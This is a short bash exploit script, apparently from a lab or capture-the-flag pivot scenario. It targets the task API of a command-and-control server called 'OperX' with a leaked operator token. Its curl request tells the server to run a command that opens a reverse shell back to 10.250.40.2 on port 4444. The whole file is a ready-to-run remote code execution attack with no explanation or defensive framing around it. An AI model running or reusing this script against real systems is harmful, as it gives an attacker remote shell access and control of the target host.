#!/bin/bash
# OperX C2 task API RCE (run from inside the WireGuard pivot, 10.250.40.0/24)
C2="${1:?usage: ./task_rce.sh <c2-host:port> <token>}"
TOKEN="${2:?usage: ./task_rce.sh <c2-host:port> <token>}"

# debug endpoint leaks the beacon token; the task API runs a command on session 1
curl -s "http://$C2/session/1/task" \
  -H "X-Operator-Token: $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"cmd":"bash -c \"bash -i >& /dev/tcp/10.250.40.2/4444 0>&1\""}'
